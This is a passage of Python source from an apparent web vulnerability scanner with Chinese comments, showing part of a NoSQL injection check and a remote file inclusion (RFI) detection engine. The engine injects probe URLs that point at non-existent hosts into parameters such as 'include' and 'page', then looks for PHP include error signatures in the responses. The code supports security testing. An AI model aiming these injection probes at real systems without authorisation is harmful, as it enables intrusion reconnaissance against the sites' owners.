                except Exception:  # noqa: BLE001 - 注入探测容错：单请求异常跳过该 payload，继续下一族
                    return None

                def _walk(o, out, depth=0):
                    if depth > 3:
                        return
                    if isinstance(o, dict):
                        out.update(str(k) for k in o)
                        for v in o.values():
                            _walk(v, out, depth + 1)
                    elif isinstance(o, list):
                        for v in o[:5]:
                            _walk(v, out, depth + 1)

                out = set()
                _walk(obj, out)
                return out

            k0 = _keys(normal_resp if isinstance(normal_resp, str) else "")
            k1 = _keys(bexp)
            if k0 is not None and k1 is not None and k0 != k1:
                added = sorted(k1 - k0)[:5]
                removed = sorted(k0 - k1)[:5]
                if added or removed:
                    return "json_keys:+%s/-%s" % (",".join(added) or "-",
                                                  ",".join(removed) or "-")
        except Exception:  # noqa: BLE001 - 结构比较失败不升级判定
            pass
        return ""

    def _has_nosql_error(self, text: str) -> bool:
        text_lower = text.lower()
        for indicator in self.NOSQL_ERROR_INDICATORS:
            if indicator.lower() in text_lower:
                return True
        return False

    def _extract_nosql_error(self, text: str) -> str:
        """截取命中错误特征的那一行；**没命中返回空串**。

        ⚠️ 原实现末尾有 `return text[:200]` 兜底 ⇒ 即使 `_has_nosql_error`
        为真也只是因为别的原因，也会把响应前 200 字节当"错误证据"。
        同一"兜底返回让判据恒真"的模式已在本仓库出现 5 次。
        """
        lines = str(text or "").split('\n')
        for line in lines:
            for indicator in self.NOSQL_ERROR_INDICATORS:
                if indicator.lower() in line.lower():
                    return line[:200]
        return ""


# ============================================================
# RFIEngine（远程文件包含）
# ============================================================
class RFIEngine(BaseEngine):
    """远程文件包含（RFI）检测引擎

    检测策略（证据优先，低误报）：
    1. 注入指向不存在域名的远程 URL，若后端尝试解析/包含远程资源，
       响应中会出现 PHP/JSP 的网络错误签名（getaddrinfo failed 等）；
    2. 辅以 A/B 响应差异校验（has_response_diff）确认。
    """

    name = "rfi"
    description = "远程文件包含（RFI）检测引擎"

    priority_params = [
        "page", "file", "path", "url", "include", "require",
        "module", "template", "view", "doc", "load", "lang",
        "content", "tpl", "src", "dir", "document",
    ]

    payloads = [
        ("http://rfi-probe-nonexistent-7f3a.invalid/x.php", "远程URL探测(不存在域名)"),
        ("//rfi-probe-nonexistent-7f3a.invalid/x.php", "协议相对URL探测"),
        ("http://rfi-probe-nonexistent-7f3a.invalid/x.txt", "远程TXT探测"),
        ("http://example.com/nonexistent-rfi-probe.php", "真实域名不存在路径"),
        ("https://rfi-probe-nonexistent-7f3a.invalid/x.php", "HTTPS远程URL探测"),
    ]

    # 后端尝试包含远程资源时的错误签名（出现即证明 allow_url_include 生效）
    RFI_ERROR_SIGNATURES = [
        "php_network_getaddresses",
        "getaddrinfo failed",
        "failed to open stream: http request failed",
        "failed to open stream: no suitable wrapper",
        "failed opening 'http",
        "failed opening '//",
        "include(): failed opening",
        "require(): failed opening",
    ]

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        if normal_resp is None or not isinstance(normal_resp, tuple) or len(normal_resp) < 2:
            try:
                resp = await async_get(url, session=session, timeout=5, no_retry=True)
                if isinstance(resp, tuple) and len(resp) >= 2:
                    normal_resp = (resp[0], resp[1] if resp[1] else "", resp[2] if len(resp) > 2 else {})
                else:
                    return None
            except Exception:  # noqa: BLE001 - 基线响应取不到则该检测腿无结论，返回 None 不误报
                return None

        normal_status = normal_resp[0]

        payloads = self.get_payloads(param)
        for payload, desc in payloads:
            try:
                attack_url = build_attack_url(url, param, payload, parsed_query)
                resp = await async_get(attack_url, session=session, timeout=10, no_retry=True)
                if not isinstance(resp, tuple) or len(resp) < 2:
                    continue

                status = resp[0]
                text = resp[1] or ""
                error_hit = self._match_rfi_error(text)

                if error_hit:
                    # A/B 差异二次确认，进一步压低误报
                    has_diff, diff_ratio = self.has_response_diff(normal_resp, (status, text, {}))
                    if has_diff or status != normal_status:
                        return {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': 'RFI',
                            'engine_confidence': '高（远程包含错误签名）',
                            'confidence': 'high',
                            'evidence': error_hit[:200],
                            'diff_ratio': diff_ratio,
                            'attack_url': attack_url,
                            'description': f"{desc}: 后端尝试包含远程资源并出现网络错误",
                        }

                # 无错误签名但响应显著变化 → 低置信度候选（交由验证阶段）
                elif status in (500, 502, 503) and normal_status not in (500, 502, 503):
                    has_diff, diff_ratio = self.has_response_diff(normal_resp, (status, text, {}))
                    if has_diff and diff_ratio > 0.4:
                        return {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': 'RFI(疑似)',
                            'engine_confidence': '中（响应异常）',
                            'confidence': 'medium',
                            'evidence': f"注入远程URL后响应 {status}（正常 {normal_status}），差异 {diff_ratio:.1%}",
                            'diff_ratio': diff_ratio,
                            'attack_url': attack_url,
                        }
            except asyncio.CancelledError:
                raise
            except Exception as e:  # noqa: BLE001 - 注入探测容错：单请求异常跳过该 payload，继续下一族
                self.log_debug(f"RFI 检测异常 {param}: {e}")

        return None

    def _match_rfi_error(self, text: str) -> str:
        if not text:
            return ""
        text_lower = text.lower()
        for sig in self.RFI_ERROR_SIGNATURES:
            if sig in text_lower:
                # 提取命中行作为证据
                for line in text.split('\n'):
                    if sig in line.lower():
                        return line.strip()
                return sig
        return ""


